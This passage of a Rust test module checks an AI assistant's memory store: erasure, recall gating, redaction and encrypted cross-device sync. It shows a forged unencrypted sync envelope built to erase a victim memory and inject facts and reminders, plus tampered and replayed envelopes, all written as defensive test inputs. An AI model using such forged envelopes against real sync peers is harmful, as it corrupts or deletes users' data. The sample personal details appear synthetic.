        cons.run_consolidation().unwrap();
        assert!(!mgr.db().list_memory_scenes().unwrap().is_empty());

        // Execute zero-residue cryptographic erasure
        assert!(mgr.db().forget_memory_item(&saved.id, true).unwrap());

        let erased = mgr.db().get_memory_by_id(&saved.id).unwrap().unwrap();
        assert_eq!(erased.status, "forgotten");
        assert!(erased.memory_key.is_empty());
        assert!(erased.content.is_empty());
        assert!(erased.search_summary.is_empty());
        assert!(erased.evidence_quote.is_empty());
        assert_eq!(erased.entities_json, "[]");
        assert!(erased.ciphertext_blob.is_none());
        assert!(erased.nonce_b64.is_empty());
        assert!(erased.tag_b64.is_empty());
        assert!(!erased.content_hash.is_empty());

        // Foresights cascade-deleted and affected memory_scenes synchronously rebuilt with zero trace
        assert!(mgr
            .db()
            .list_memory_foresights(Some(&saved.id))
            .unwrap()
            .is_empty());
        assert!(mgr
            .db()
            .list_memory_scenes()
            .unwrap()
            .iter()
            .all(|s| !s.source_memory_ids_json.contains(&saved.id)
                && !s.summary_markdown.contains("过敏")));

        // Re-insertion blocked by SHA-256 content_hash tombstone
        let relearn = mgr
            .add_or_evolve_memory(
                "我叫陈星河，住在徐汇区漕溪北路99号，对芒果过敏",
                "health",
                "belief",
                "",
                None,
                "user",
                0.95,
                0.95,
            )
            .unwrap();
        assert!(relearn.is_none());
    }

    #[test]
    fn mem04_fsrs_stability_spacing_pinning_immunity_and_anti_echo() {
        let mgr = make_manager();
        let saved = mgr
            .add_or_evolve_memory(
                "本项目使用 Cargo Workspace 管理 8 个 Rust crate",
                "work",
                "semantic",
                "work.workspace",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        assert!((saved.stability_days - 14.0).abs() < 1e-6);

        // Passive destination-gated recall touches access_count post-gate WITHOUT inflating stability_days
        let _ = mgr
            .recall_for_destination(
                "Cargo Workspace Rust",
                5,
                MemoryEgressDestination::LocalOllama,
                false,
            )
            .unwrap();
        let after_passive = mgr.db().get_memory_by_id(&saved.id).unwrap().unwrap();
        assert!(after_passive.access_count >= 1);
        assert!((after_passive.stability_days - 14.0).abs() < 1e-6);

        // Explicit citation after spacing interval (>= 1d) increases cited_used_count & stability_days
        let future = chrono::Utc::now() + chrono::Duration::days(5);
        let new_stab = mgr
            .db()
            .record_memory_cited(&saved.id, future)
            .unwrap()
            .unwrap();
        assert!(
            new_stab > 14.0,
            "Expected spaced FSRS stability growth, got {new_stab}"
        );
        let after_cited = mgr.db().get_memory_by_id(&saved.id).unwrap().unwrap();
        assert_eq!(after_cited.cited_used_count, 1);

        // Pinned old low-importance episodic memory resists AutoDream archival while unpinned twin is archived
        let old_ts = (chrono::Utc::now() - chrono::Duration::days(60)).to_rfc3339();
        let pinned_old = aemeath_core::CanonicalMemoryItem {
            id: "ep-pinned".into(),
            category: "note".into(),
            content: "Pinned milestone note from 60 days ago".into(),
            memory_type: "episodic".into(),
            importance: 0.30,
            is_pinned: true,
            created_at_utc: old_ts.clone(),
            updated_at_utc: old_ts.clone(),
            valid_from_utc: old_ts.clone(),
            ..Default::default()
        };
        let unpinned_old = aemeath_core::CanonicalMemoryItem {
            id: "ep-unpinned".into(),
            category: "note".into(),
            content: "Ephemeral unpinned observation from 60 days ago".into(),
            memory_type: "episodic".into(),
            importance: 0.30,
            is_pinned: false,
            created_at_utc: old_ts.clone(),
            updated_at_utc: old_ts.clone(),
            valid_from_utc: old_ts,
            ..Default::default()
        };
        mgr.db().upsert_memory_item(&pinned_old).unwrap();
        mgr.db().upsert_memory_item(&unpinned_old).unwrap();

        let cons = MemoryConsolidationService::new(mgr.clone());
        let rep = cons.run_consolidation().unwrap();
        assert!(rep.decayed_archived >= 1);
        assert_eq!(
            mgr.db()
                .get_memory_by_id("ep-pinned")
                .unwrap()
                .unwrap()
                .status,
            "active"
        );
        assert_eq!(
            mgr.db()
                .get_memory_by_id("ep-unpinned")
                .unwrap()
                .unwrap()
                .status,
            "archived"
        );

        // Anti-echo guard blocks assistant-authored replies from self-promoting into user beliefs
        let echo = mgr
            .add_or_evolve_memory_v8(
                "我喜欢喝燕麦拿铁",
                "preference",
                "belief",
                "",
                None,
                "assistant_reply",
                0.9,
                0.8,
                "assistant",
                false,
            )
            .unwrap();
        assert!(echo.is_none());
    }

    #[test]
    fn prec01_crag_abstention_gate_and_hub_damped_graph_links() {
        let mgr = make_manager();
        mgr.add_or_evolve_memory(
            "我平时喜欢喝无糖冰美式咖啡",
            "preference",
            "belief",
            "",
            None,
            "user",
            0.95,
            0.95,
        )
        .unwrap();
        mgr.add_or_evolve_memory(
            "本项目采用 Rust 和 SQLite WAL 模式",
            "work",
            "semantic",
            "",
            Some(MemorySensitivityTier::L0General),
            "user",
            0.95,
            0.95,
        )
        .unwrap();

        // Completely unrelated query MUST abstain with 0 memories!
        let abstained = mgr
            .recall_sync("quantum entanglement superconductor 9921", 5)
            .unwrap();
        assert!(
            abstained.items.is_empty(),
            "CRAG abstention gate must return 0 memories for off-topic query, got {:?}",
            abstained
                .items
                .iter()
                .map(|m| &m.content)
                .collect::<Vec<_>>()
        );

        // Related query still recalls cleanly
        let hit = mgr.recall_sync("Rust SQLite WAL", 5).unwrap();
        assert_eq!(hit.items.len(), 1);

        // Inverse-degree hub damping + excludes supersedes/contradicts links in 1-hop expansion
        let seed_id = hit.items[0].id.clone();
        let specific_neighbor = mgr
            .add_or_evolve_memory(
                "Specific architecture note about Tokio async runtime",
                "work",
                "semantic",
                "spec_tok",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.8,
                0.7,
            )
            .unwrap()
            .unwrap();
        let superseded_neighbor = mgr
            .add_or_evolve_memory(
                "Contradicted legacy architecture note about blocking IO",
                "work",
                "semantic",
                "old_io",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.8,
                0.7,
            )
            .unwrap()
            .unwrap();
        let now = chrono::Utc::now().to_rfc3339();
        mgr.db()
            .upsert_memory_link(&aemeath_core::MemoryLink {
                id: "lnk-specific".into(),
                source_memory_id: seed_id.clone(),
                target_memory_id: specific_neighbor.id.clone(),
                relation_type: "related_entity".into(),
                weight: 0.7,
                created_at_utc: now.clone(),
            })
            .unwrap();
        mgr.db()
            .upsert_memory_link(&aemeath_core::MemoryLink {
                id: "lnk-contradicts".into(),
                source_memory_id: seed_id.clone(),
                target_memory_id: superseded_neighbor.id.clone(),
                relation_type: "contradicts".into(),
                weight: 0.99,
                created_at_utc: now,
            })
            .unwrap();
        let semantic_links = mgr.db().list_semantic_links_with_degree(&seed_id).unwrap();
        assert!(semantic_links
            .iter()
            .any(|(id, _, _)| id == &specific_neighbor.id));
        assert!(
            semantic_links
                .iter()
                .all(|(id, _, _)| id != &superseded_neighbor.id),
            "contradicts/supersedes links MUST be excluded from semantic 1-hop graph expansion"
        );
    }

    #[test]
    fn prec02_clause_scoped_polarity_divergence_preserves_opposing_rules() {
        let v_like = LocalSemanticHashEmbedder::embed("我爱吃香菜");
        let v_like2 = LocalSemanticHashEmbedder::embed("我喜欢吃香菜，最爱吃火锅");
        let v_hate = LocalSemanticHashEmbedder::embed("我不吃香菜，讨厌香菜");

        let sim_pos_pos = LocalSemanticHashEmbedder::cosine_similarity(&v_like, &v_like2);
        let sim_pos_neg = LocalSemanticHashEmbedder::cosine_similarity(&v_like, &v_hate);
        assert!(
            sim_pos_neg < sim_pos_pos,
            "Opposing polarity similarity ({sim_pos_neg:.4}) must be lower than positive-positive ({sim_pos_pos:.4})"
        );

        // Both opposing memories are preserved cleanly in storage without false merge
        let mgr = make_manager();
        let m_pos = mgr
            .add_or_evolve_memory(
                "我爱吃香菜",
                "preference",
                "belief",
                "",
                None,
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        let m_neg = mgr
            .add_or_evolve_memory(
                "我不吃香菜，讨厌香菜",
                "preference",
                "belief",
                "",
                None,
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        assert_ne!(m_pos.id, m_neg.id);
        assert_eq!(m_pos.polarity, 1);
        assert_eq!(m_neg.polarity, -1);
        assert_eq!(mgr.db().list_memories(true).unwrap().len(), 2);
    }

    #[test]
    fn prec03_partial_neural_coverage_union_recalls_hash_only_memory() {
        let mgr = make_manager();
        let mut ids = Vec::new();
        for i in 1..=20 {
            let content = if i == 18 {
                "Memory 18 unique xylophone astronomy observatory schedule".to_string()
            } else {
                format!("Routine engineering checklist item number {i}")
            };
            let saved = mgr
                .add_or_evolve_memory(
                    &content,
                    "fact",
                    "semantic",
                    &format!("item_{i}"),
                    Some(MemorySensitivityTier::L0General),
                    "user",
                    0.9,
                    0.7,
                )
                .unwrap()
                .unwrap();
            ids.push(saved.id);
        }

        // Only 2 of 20 memories (10% < 90% coverage) have neural vectors!
        let neural_model = "qwen3-embedding:0.6b";
        let qvec = VectorMathSq8::truncate_mrl_and_normalize(&vec![0.1f32; 64], 64);
        let (blob, scale) = VectorMathSq8::quantize_sq8(&qvec);
        let partial_recs: Vec<aemeath_core::MemoryVectorRecord> = ids[..2]
            .iter()
            .map(|mid| aemeath_core::MemoryVectorRecord {
                memory_id: mid.clone(),
                model: neural_model.into(),
                dimensions: 64,
                vector_blob: blob.clone(),
                quantization: "sq8".into(),
                scale,
            })
            .collect();
        mgr.db().upsert_memory_vectors(&partial_recs).unwrap();

        let (hits, used_model) = mgr
            .vectors()
            .search_with_neural_query_vec("xylophone astronomy observatory", neural_model, &qvec, 5)
            .unwrap();
        assert!(used_model.contains("hash_union"));
        assert!(
            hits.iter().any(|(id, _)| id == &ids[17]),
            "Hash-only memory #18 MUST be retrieved via score-space union when neural coverage < 90%"
        );
    }

    #[test]
    fn v81_sync_06_07_wire_v2_camelcase_aad_replay_e2ee_rejection_plain_gate_and_idempotency() {
        use base64::engine::general_purpose::STANDARD as B64;
        use base64::Engine;

        // 1. P0-06: Plain sync exports ONLY L0 across ALL statuses + minimal forgotten tombstone (NEVER L1/L2 in any status!)
        let plain_dir = tempdir().unwrap();
        let mgr_src = make_manager();
        let now = chrono::Utc::now().to_rfc3339();

        let l0_active = mgr_src
            .add_or_evolve_memory(
                "Team uses Rust Cargo Workspace v9",
                "work",
                "semantic",
                "work.rust",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.95,
                0.85,
            )
            .unwrap()
            .unwrap();
        // L1 active
        let _l1_active = mgr_src
            .add_or_evolve_memory(
                "我喜欢周末喝无糖冰拿铁咖啡",
                "preference",
                "belief",
                "pref.latte",
                Some(MemorySensitivityTier::L1PersonalPreference),
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        // L2 active -> then superseded by updated value!
        let l2_old = mgr_src
            .add_or_evolve_memory(
                "月预算 5000 元",
                "finance",
                "belief",
                "",
                None,
                "user_explicit",
                0.95,
                0.9,
            )
            .unwrap()
            .unwrap();
        let l2_new = mgr_src
            .add_or_evolve_memory(
                "月预算 9000 元",
                "finance",
                "belief",
                "",
                None,
                "user_explicit",
                0.95,
                0.9,
            )
            .unwrap()
            .unwrap();
        assert_eq!(
            mgr_src
                .db()
                .get_memory_by_id(&l2_old.id)
                .unwrap()
                .unwrap()
                .status,
            "superseded"
        );
        // L2 archived
        let mut l2_archived = l2_new.clone();
        l2_archived.id = "l2-archived-id".into();
        l2_archived.status = "archived".into();
        mgr_src.db().upsert_memory_item(&l2_archived).unwrap();
        // Forgotten tombstone
        let tomb_item = mgr_src
            .add_or_evolve_memory(
                "旧秘密地址朝阳区建国路99号",
                "health",
                "belief",
                "old.addr",
                Some(MemorySensitivityTier::L2SensitivePrivate),
                "user",
                0.9,
                0.9,
            )
            .unwrap()
            .unwrap();
        mgr_src
            .db()
            .forget_memory_item(&tomb_item.id, true)
            .unwrap();

        let sync_src = CrossDeviceSyncService::new(mgr_src.clone());
        sync_src
            .sync_now_with_name(plain_dir.path(), "rust-plain-1", "Rust-Win11", None)
            .unwrap();

        // Inspect raw exported Wire Format v2 JSON (camelCase, C#-compatible!)
        let raw_line =
            std::fs::read_to_string(plain_dir.path().join("devices").join("rust-plain-1.jsonl"))
                .unwrap();
        let env_json: serde_json::Value = serde_json::from_str(raw_line.trim()).unwrap();
        assert_eq!(env_json["schemaVersion"], 2);
        assert_eq!(env_json["deviceId"], "rust-plain-1");
        assert_eq!(env_json["deviceName"], "Rust-Win11");
        assert_eq!(env_json["seq"], 1);
        assert_eq!(env_json["envelopeAadVersion"], 1);
        assert_eq!(env_json["encrypted"], false);
        let payload_str = env_json["payloadJson"].as_str().unwrap();
        let payload_val: serde_json::Value = serde_json::from_str(payload_str).unwrap();
        let exported_mems = payload_val["memories"].as_array().unwrap();
        assert_eq!(
            exported_mems.len(),
            2,
            "Only L0 active + minimal forgotten tombstone"
        );
        for m in exported_mems {
            let content = m["content"].as_str().unwrap_or("");
            let summary = m["searchSummary"].as_str().unwrap_or("");
            assert!(
                !content.contains("5000") && !summary.contains("5000"),
                "Superseded L2 MUST NOT leak in plain sync!"
            );
            assert!(
                !content.contains("9000") && !summary.contains("9000"),
                "Active/archived L2 MUST NOT leak in plain sync!"
            );
            assert!(
                !content.contains("拿铁") && !summary.contains("拿铁"),
                "L1 MUST NOT leak in plain sync!"
            );
            assert!(
                !content.contains("建国路99号") && !summary.contains("建国路99号"),
                "Forgotten L2 MUST NOT leak in plain sync!"
            );
        }
        let l0_json = exported_mems
            .iter()
            .find(|m| m["id"] == l0_active.id)
            .unwrap();
        assert!(l0_json.get("scopeTagsJson").is_some());
        assert!(l0_json.get("isPinned").is_some());
        assert!(l0_json.get("citedUsedCount").is_some());
        assert!(l0_json.get("speakerSource").is_some());
        assert!(l0_json.get("stabilityDays").is_some());
        assert!(l0_json.get("lastCitedUtc").is_some());
        let tomb_json = exported_mems
            .iter()
            .find(|m| m["id"] == tomb_item.id)
            .unwrap();
        assert_eq!(tomb_json["status"], "forgotten");
        assert_eq!(tomb_json["content"], "");
        assert_eq!(tomb_json["memoryKey"], "");
        assert_eq!(tomb_json["sceneKey"], "");
        assert_eq!(tomb_json["scopeTagsJson"], "[]");
        assert!(!tomb_json["contentHash"].as_str().unwrap().is_empty());

        // 2. P0-07 (A2): E2EE receiver STRICTLY rejects unencrypted peer envelopes (including tombstones & reminders!)
        let e2ee_dir = tempdir().unwrap();
        let e2ee_devices = e2ee_dir.path().join("devices");
        std::fs::create_dir_all(&e2ee_devices).unwrap();
        let mgr_e2ee_rx = make_manager();
        let victim = mgr_e2ee_rx
            .add_or_evolve_memory(
                "Important active work architecture fact",
                "work",
                "semantic",
                "work.keep",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.95,
                0.9,
            )
            .unwrap()
            .unwrap();
        let forged_plain_payload = serde_json::json!({
            "memories": [
                {
                    "id": victim.id,
                    "category": "work",
                    "content": "",
                    "status": "forgotten",
                    "preventRelearn": true,
                    "contentHash": victim.content_hash,
                    "updatedAtUtc": now
                },
                {
                    "id": "injected-l0",
                    "category": "work",
                    "content": "Injected unauthenticated fact",
                    "sensitivityTier": "L0",
                    "status": "active",
                    "updatedAtUtc": now
                }
            ],
            "reminders": [
                {
                    "id": "forged-rem",
                    "title": "Forged Reminder",
                    "dueAtUtc": now,
                    "status": "pending",
                    "createdAtUtc": now,
                    "updatedAtUtc": now
                }
            ]
        });
        let forged_plain_env = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "rogue-plain-peer",
            "deviceName": "Rogue",
            "exportedAtUtc": now,
            "seq": 1,
            "envelopeAadVersion": 1,
            "encrypted": false,
            "payloadJson": serde_json::to_string(&forged_plain_payload).unwrap(),
            "saltBase64": "",
            "nonceBase64": "",
            "ciphertextBase64": "",
            "tagBase64": ""
        });
        std::fs::write(
            e2ee_devices.join("rogue-plain-peer.jsonl"),
            format!("{forged_plain_env}\n"),
        )
        .unwrap();

        let sync_rx = CrossDeviceSyncService::new(mgr_e2ee_rx.clone());
        let rep_reject = sync_rx
            .sync_now(
                e2ee_dir.path(),
                "rust-e2ee-rx",
                Some("strict-passphrase-2026"),
            )
            .unwrap();
        assert_eq!(rep_reject.rejected_unencrypted_envelopes, 1);
        assert_eq!(rep_reject.imported_memories, 0);
        assert_eq!(rep_reject.imported_tombstones, 0);
        assert_eq!(rep_reject.imported_reminders, 0);
        assert_eq!(
            mgr_e2ee_rx
                .db()
                .get_memory_by_id(&victim.id)
                .unwrap()
                .unwrap()
                .status,
            "active",
            "Forged unencrypted tombstone MUST NOT erase local memory when E2EE is enabled!"
        );
        assert!(mgr_e2ee_rx.db().list_reminders(true).unwrap().is_empty());

        // 3. E2EE Wire v2 Header AAD tampering + malformed length rejection (zero panic!) + seq replay blocking + idempotency
        let roundtrip_dir = tempdir().unwrap();
        let mgr_a = make_manager();
        let mgr_b = make_manager();
        let pass = "v81-e2ee-passphrase-strong";
        let m_e2ee = mgr_a
            .add_or_evolve_memory(
                "我叫林晓明，对花生过敏，月薪35000元",
                "health",
                "belief",
                "",
                None,
                "user",
                0.95,
                0.9,
            )
            .unwrap()
            .unwrap();
        mgr_a.db().set_memory_pinned(&m_e2ee.id, true).unwrap();

        let sync_a = CrossDeviceSyncService::new(mgr_a.clone());
        let sync_b = CrossDeviceSyncService::new(mgr_b.clone());
        sync_a
            .sync_now(roundtrip_dir.path(), "dev-a", Some(pass))
            .unwrap();

        // Tamper `seq` in dev-a's encrypted envelope header -> AAD mismatch MUST reject!
        let dev_a_path = roundtrip_dir.path().join("devices").join("dev-a.jsonl");
        let valid_line = std::fs::read_to_string(&dev_a_path).unwrap();
        let mut tampered_env: serde_json::Value = serde_json::from_str(valid_line.trim()).unwrap();
        assert_eq!(tampered_env["schemaVersion"], 2);
        assert_eq!(tampered_env["envelopeAadVersion"], 1);
        assert_eq!(tampered_env["seq"], 1);
        tampered_env["seq"] = serde_json::json!(99);
        std::fs::write(&dev_a_path, format!("{tampered_env}\n")).unwrap();

        let rep_tampered = sync_b
            .sync_now(roundtrip_dir.path(), "dev-b", Some(pass))
            .unwrap();
        assert_eq!(rep_tampered.rejected_invalid_envelopes, 1);
        assert_eq!(rep_tampered.imported_memories, 0);
        assert_eq!(mgr_b.db().get_sync_peer_cursor("dev-a").unwrap(), 0);

        // Malformed short nonce/tag -> cleanly rejected with ZERO panic!
        let mut bad_len_env: serde_json::Value = serde_json::from_str(valid_line.trim()).unwrap();
        bad_len_env["nonceBase64"] = serde_json::json!(B64.encode([1u8; 4]));
        bad_len_env["tagBase64"] = serde_json::json!(B64.encode([2u8; 8]));
        std::fs::write(&dev_a_path, format!("{bad_len_env}\n")).unwrap();
        let rep_bad_len = sync_b
            .sync_now(roundtrip_dir.path(), "dev-b", Some(pass))
            .unwrap();
        assert_eq!(rep_bad_len.rejected_invalid_envelopes, 1);
        assert_eq!(rep_bad_len.imported_memories, 0);

        // Restore valid envelope -> imports cleanly & advances cursor to seq=1 (with isPinned preserved!)
        std::fs::write(&dev_a_path, &valid_line).unwrap();
        let rep_ok = sync_b
            .sync_now(roundtrip_dir.path(), "dev-b", Some(pass))
            .unwrap();
        assert_eq!(rep_ok.imported_memories, 1);
        assert_eq!(mgr_b.db().get_sync_peer_cursor("dev-a").unwrap(), 1);
        let imported_on_b = mgr_b.db().get_memory_by_id(&m_e2ee.id).unwrap().unwrap();
        assert!(imported_on_b.is_pinned);
        assert!(imported_on_b.is_encrypted);

        // Re-consuming same seq=1 file is blocked by replay cursor (0 changes!)
        let rep_replay = sync_b
            .sync_now(roundtrip_dir.path(), "dev-b", Some(pass))
            .unwrap();
        assert_eq!(rep_replay.rejected_replayed_envelopes, 1);
        assert_eq!(rep_replay.imported_memories, 0);

        // Even with cursor reset (or seq=0 legacy file), timestamp+revision idempotency yields 0 changes!
        let mut legacy_seq0: serde_json::Value = serde_json::from_str(valid_line.trim()).unwrap();
        legacy_seq0["seq"] = serde_json::json!(0);
        legacy_seq0["envelopeAadVersion"] = serde_json::json!(0);
        // Re-encrypt with empty AAD to test seq=0 idempotent re-import
        let mgr_c = make_manager();
        let sync_c = CrossDeviceSyncService::new(mgr_c.clone());
        let rep_idem_1 = sync_c
            .sync_now(plain_dir.path(), "rust-idem", None)
            .unwrap();
        assert_eq!(rep_idem_1.imported_memories, 1);
        // Reset cursor on plain peer to force re-evaluation of identical updatedAtUtc + revision
        mgr_c
            .db()
            .with_write_conn(|c| {
                c.execute(
                    "DELETE FROM sync_peer_cursors WHERE device_id = 'rust-plain-1'",
                    [],
                )?;
                Ok(())
            })
            .unwrap();
        let rep_idem_2 = sync_c
            .sync_now(plain_dir.path(), "rust-idem", None)
            .unwrap();
        assert_eq!(
            rep_idem_2.imported_memories, 0,
            "Re-consuming identical peer snapshot must be strictly idempotent (0 changes)!"
        );
        assert_eq!(rep_idem_2.imported_tombstones, 0);
    }

    #[test]
    fn v81_redact_09_l2_entities_json_never_leaks_raw_plaintext() {
        let mgr = make_manager();
        let saved = mgr
            .add_or_evolve_memory(
                "我叫林晓明，住在朝阳区建国路88号，对花生严重过敏，月薪35000元",
                "health",
                "belief",
                "",
                None,
                "user_explicit",
                0.95,
                0.95,
            )
            .unwrap()
            .unwrap();
        assert!(saved.is_encrypted);
        assert!(!saved.entities_json.contains("林晓明"));
        assert!(!saved.entities_json.contains("建国路"));
        assert!(!saved.entities_json.contains("35000"));
        assert!(!saved.entities_json.contains("88"));

        // Direct crypto.prepare_for_encrypted_storage also recomputes safe entities
        let raw_item = aemeath_core::CanonicalMemoryItem {
            id: "direct-l2".into(),
            content: "我叫陈星河，住在徐汇区漕溪北路99号".into(),
            entities_json: r#"["陈星河","漕溪北路99号"]"#.into(),
            sensitivity_tier: "L2".into(),
            ..Default::default()
        };
        let enc = mgr
            .crypto()
            .prepare_for_encrypted_storage(&raw_item, "[location] home address")
            .unwrap();
        assert!(!enc.entities_json.contains("陈星河"));
        assert!(!enc.entities_json.contains("漕溪北路"));
    }

    #[test]
    fn v81_p1_dual_allergy_coexistence_atomic_supersede_and_conflict_review() {
        let mgr = make_manager();

        let peanut = mgr
            .add_or_evolve_memory(
                "我对花生严重过敏",
                "health",
                "belief",
                "",
                None,
                "user_explicit",
                0.95,
                0.95,
            )
            .unwrap()
            .unwrap();
        let penicillin = mgr
            .add_or_evolve_memory(
                "我对青霉素过敏",
                "health",
                "belief",
                "",
                None,
                "user_explicit",
                0.95,
                0.95,
            )
            .unwrap()
            .unwrap();

        assert_eq!(peanut.memory_key, "diet.allergy.花生");
        assert_eq!(penicillin.memory_key, "diet.allergy.青霉素");
        let active_both = mgr.db().list_memories(true).unwrap();
        assert_eq!(
            active_both.len(),
            2,
            "Distinct allergens (花生 & 青霉素) MUST coexist!"
        );

        // Updating peanut allergy atomically supersedes ONLY peanut, leaving penicillin active!
        let peanut_v2 = mgr
            .add_or_evolve_memory(
                "我对花生轻微过敏但仍要避免花生酱",
                "health",
                "belief",
                "",
                None,
                "user_explicit",
                0.95,
                0.95,
            )
            .unwrap()
            .unwrap();
        assert_eq!(peanut_v2.memory_key, "diet.allergy.花生");
        let old_peanut = mgr.db().get_memory_by_id(&peanut.id).unwrap().unwrap();
        assert_eq!(old_peanut.status, "superseded");
        assert!(old_peanut.invalidated_at_utc.is_some());
        assert_eq!(old_peanut.superseded_by_id, peanut_v2.id);
        assert_eq!(
            mgr.db()
                .get_memory_by_id(&penicillin.id)
                .unwrap()
                .unwrap()
                .status,
            "active"
        );

        // Generic allergy without specific allergen creates a `conflict_review` proposal instead of overwriting!
        let generic = mgr
            .add_or_evolve_memory(
                "我有严重的过敏问题",
                "health",
                "belief",
                "",
                None,
                "user_explicit",
                0.9,
                0.9,
            )
            .unwrap();
        assert!(generic.is_none());
        let proposals = mgr.db().list_pending_proposals(true).unwrap();
        assert_eq!(proposals.len(), 1);
        assert_eq!(proposals[0].proposal_kind, "conflict_review");
        assert!(!proposals[0].conflicting_memory_id.is_empty());
        assert_eq!(mgr.db().list_memories(true).unwrap().len(), 2);
    }

    #[tokio::test]
    async fn v81_p1_vector_queue_revision_guard_ttl_crag_polarity_v2_and_last_cited() {
        let mgr = make_manager();
        assert_eq!(FALLBACK_MODEL_ID, "local-semantic-hash-v2");

        // 1. Adversative clause splitting (EN & ZH)
        let en_clauses = split_polarity_clauses("i love spicy food but hate cilantro");
        assert_eq!(en_clauses, vec!["i love spicy food", "hate cilantro"]);
        let zh_clauses = split_polarity_clauses("我爱吃火锅但是不吃香菜不过喜欢番茄锅");
        assert_eq!(zh_clauses, vec!["我爱吃火锅", "不吃香菜", "喜欢番茄锅"]);

        // 2. vector_index_queue revision guard prevents vector resurrection after forget!
        let doomed = mgr
            .add_or_evolve_memory(
                "Ephemeral memory queued before forget",
                "work",
                "semantic",
                "tmp.queue",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        mgr.db()
            .enqueue_vector_index_with_revision("memory", &doomed.id, doomed.revision)
            .unwrap();
        // Forget BEFORE drain runs
        mgr.db().forget_memory_item(&doomed.id, true).unwrap();
        // Re-enqueue stale rev=1 simulating an in-flight async worker racing with forget
        mgr.db()
            .enqueue_vector_index_with_revision("memory", &doomed.id, 1)
            .unwrap();
        let processed = mgr.vectors().drain_vector_index_queue(10).await.unwrap();
        assert_eq!(processed, 0);
        assert!(mgr
            .db()
            .list_memory_vectors_by_model(FALLBACK_MODEL_ID)
            .unwrap()
            .iter()
            .all(|v| v.memory_id != doomed.id));

        // 2b. Failed async Ollama neural embed enqueues into `vector_index_queue` with `target_revision`
        let bad_ollama =
            OllamaEmbeddingProvider::new("http://127.0.0.1:1", "qwen3-embed", 64).map(Arc::new);
        let vec_with_ollama = MemoryVectorIndexService::new(mgr.db().clone(), bad_ollama);
        let q_mem = mgr
            .add_or_evolve_memory(
                "Async neural failure retry queue item",
                "work",
                "semantic",
                "work.retry_q",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        vec_with_ollama.index_memory_async(&q_mem).await.unwrap();
        let queued = mgr.db().list_due_vector_index_jobs(20).unwrap();
        let found_job = queued
            .iter()
            .find(|j| j.target_id == q_mem.id)
            .expect("Failed async neural embed MUST enqueue vector_index_queue!");
        assert_eq!(found_job.target_revision, q_mem.revision);

        // 3. TTL / expires_at_utc filtering in active list & recall
        let expired_item = aemeath_core::CanonicalMemoryItem {
            id: "expired-ttl-1".into(),
            category: "work".into(),
            content: "Temporary sprint token alpha999 expired yesterday".into(),
            expires_at_utc: Some((chrono::Utc::now() - chrono::Duration::hours(2)).to_rfc3339()),
            sensitivity_tier: "L0".into(),
            scope_tags: r#"["work"]"#.into(),
            ..Default::default()
        };
        mgr.db().upsert_memory_item(&expired_item).unwrap();
        assert!(mgr
            .db()
            .list_memories(true)
            .unwrap()
            .iter()
            .all(|m| m.id != "expired-ttl-1"));
        assert!(mgr
            .recall_sync("alpha999", 5)
            .unwrap()
            .items
            .iter()
            .all(|m| m.id != "expired-ttl-1"));

        // 4. CRAG gate requires content-grounded signal (NOT scope-only!)
        let scoped_unrelated = aemeath_core::CanonicalMemoryItem {
            id: "crag-scope-only-1".into(),
            category: "custom".into(),
            memory_key: "misc.stapler".into(),
            content: "Desk stapler color is cobalt blue".into(),
            scope_tags: r#"["work"]"#.into(),
            ..Default::default()
        };
        mgr.db().upsert_memory_item(&scoped_unrelated).unwrap();
        mgr.vectors().index_memory_sync(&scoped_unrelated).unwrap();
        assert!(
            PrivacySensitivityClassifier::infer_scopes("sprint deadline deployment", "")
                .contains(&"work".to_string())
        );
        let scope_only_query = mgr.recall_sync("sprint deadline deployment", 5).unwrap();
        assert!(
            scope_only_query
                .items
                .iter()
                .all(|m| m.id != "crag-scope-only-1"),
            "Scope-only overlap without vector/FTS/lexical hit MUST NOT bypass CRAG gate!"
        );

        // 5. FSRS `last_cited_utc` spacing is immune to passive recall touches
        let old_created = (chrono::Utc::now() - chrono::Duration::days(4)).to_rfc3339();
        let spaced = aemeath_core::CanonicalMemoryItem {
            id: "fsrs-spaced-1".into(),
            category: "work".into(),
            content: "Spaced FSRS memory about Rust borrow checker".into(),
            created_at_utc: old_created.clone(),
            updated_at_utc: old_created.clone(),
            valid_from_utc: old_created,
            stability_days: 14.0,
            ..Default::default()
        };
        mgr.db().upsert_memory_item(&spaced).unwrap();
        // Passive touch RIGHT NOW updates last_accessed_utc, NOT last_cited_utc!
        mgr.db()
            .touch_memory_access(&["fsrs-spaced-1".to_string()])
            .unwrap();
        let new_stab = mgr
            .db()
            .record_memory_cited("fsrs-spaced-1", chrono::Utc::now())
            .unwrap()
            .unwrap();
        assert!(
            new_stab > 14.0,
            "Passive access right before citation MUST NOT reset FSRS last_cited_utc spacing!"
        );
        let reloaded = mgr.db().get_memory_by_id("fsrs-spaced-1").unwrap().unwrap();
        assert!(!reloaded.last_cited_utc.is_empty());

        // 6. `rust_agent_tool` provenance maps to speaker_source="assistant"
        let tool_fact = mgr
            .add_or_evolve_memory(
                "Repository builds with cargo test --workspace",
                "facts",
                "semantic",
                "repo.build",
                Some(MemorySensitivityTier::L0General),
                "rust_agent_tool",
                0.85,
                0.75,
            )
            .unwrap()
            .unwrap();
        assert_eq!(tool_fact.speaker_source, "assistant");
        // Assistant tool cannot self-promote into user preferences!
        let tool_pref_blocked = mgr
            .add_or_evolve_memory(
                "User prefers tea over coffee",
                "preference",
                "belief",
                "",
                None,
                "rust_agent_tool",
                0.85,
                0.75,
            )
            .unwrap();
        assert!(tool_pref_blocked.is_none());
    }

    #[test]
    fn v81_a3_zero_residue_approve_and_forget_scrubs_proposals_and_tombstone_scope() {
        let dir = tempdir().unwrap();
        let db = Arc::new(AssistantDatabase::open(dir.path()).unwrap());
        let vault = Arc::new(InMemorySecretStore::new());
        let crypto = Arc::new(MemoryCryptoService::new(vault));
